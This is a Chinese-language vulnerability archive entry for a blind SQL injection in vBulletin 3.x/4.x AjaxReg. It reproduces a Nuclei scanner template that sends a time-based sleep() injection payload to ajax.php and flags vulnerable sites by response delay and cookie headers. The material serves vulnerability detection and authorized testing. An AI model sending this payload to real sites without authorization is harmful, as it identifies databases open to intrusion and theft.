---
title: 'vbulletin-ajaxreg-sqli: vBulletin 3.x / 4.x AjaxReg - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: vbulletin
product: vBulletin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-ajaxreg-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_yxz7fbm0dfJGKqfguAU2PP1ZTxRA5UOuPUVGZncft_Fy0veqK6APlM7zX70NQhjA8mfLhCIO6QaZ0PXd3E1U0KoBqzK2ejL6i1TFycKd5270zo
references:
- https://www.exploit-db.com/exploits/38113
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-ajaxreg-sqli.yaml
- https://blog.arpsyndicate.io/introducing-exploit-observer-more-than-shodan-exploits-less-than-vulners-23eaea466e4a
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
---

# vbulletin-ajaxreg-sqli: vBulletin 3.x / 4.x AjaxReg - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_yxz7fbm0dfJGKqfguAU2PP1ZTxRA5UOuPUVGZncft_Fy0veqK6APlM7zX70NQhjA8mfLhCIO6QaZ0PXd3E1U0KoBqzK2ejL6i1TFycKd5270zo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vBulletin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

vBulletin versions 3.x and 4.x suffer from an AjaxReg remote blind SQL injection vulnerability.

## PoC

```yaml
id: vbulletin-ajaxreg-sqli

info:
  name: vBulletin 3.x / 4.x AjaxReg - SQL Injection
  author: mastercho
  severity: critical
  description: |
    vBulletin versions 3.x and 4.x suffer from an AjaxReg remote blind SQL injection vulnerability.
  reference:
    - https://packetstormsecurity.com/files/118703/vBulletin-3.x-4.x-AjaxReg-SQL-Injection.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-89
    cpe: cpe:2.3:a:vbulletin:vbulletin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"vBulletin"
    product: vbulletin
    vendor: vbulletin
  tags: time-based-sqli,packetstorm,vbulletin,ajaxreg,sqli,vuln

http:
  - raw:
      - |
        @timeout: 20s
        POST /ajax.php?do=inforum&listforumid=(select(0)from(select(sleep(6)))v)/*'%2B(select(0)from(select(sleep(6)))v)%2B'"%2B(select(0)from(select(sleep(6)))v)%2B"*/&result=10 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        undefined&s=&securitytoken=guest

    host-redirects: true
    max-redirects: 3
    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains_any(header, "bb_lastvisit", "bb_sessionhash")'
        condition: and
# digest: 4a0a004730450220520887b818bec26ecc4f8f740af24f8997bd228d27fe12e15afa8647c21ed164022100977535a2e242a4d5d88c225c11d3161670a21f0382a675cd7691040711b25bfe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vbulletin-ajaxreg-sqli-vbulletin-3-x-4-x-ajaxreg-sql-injection.yaml`](../../pocs/2025/2025_vbulletin-ajaxreg-sqli-vbulletin-3-x-4-x-ajaxreg-sql-injection.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/38113
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-ajaxreg-sqli.yaml
- https://blog.arpsyndicate.io/introducing-exploit-observer-more-than-shodan-exploits-less-than-vulners-23eaea466e4a
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
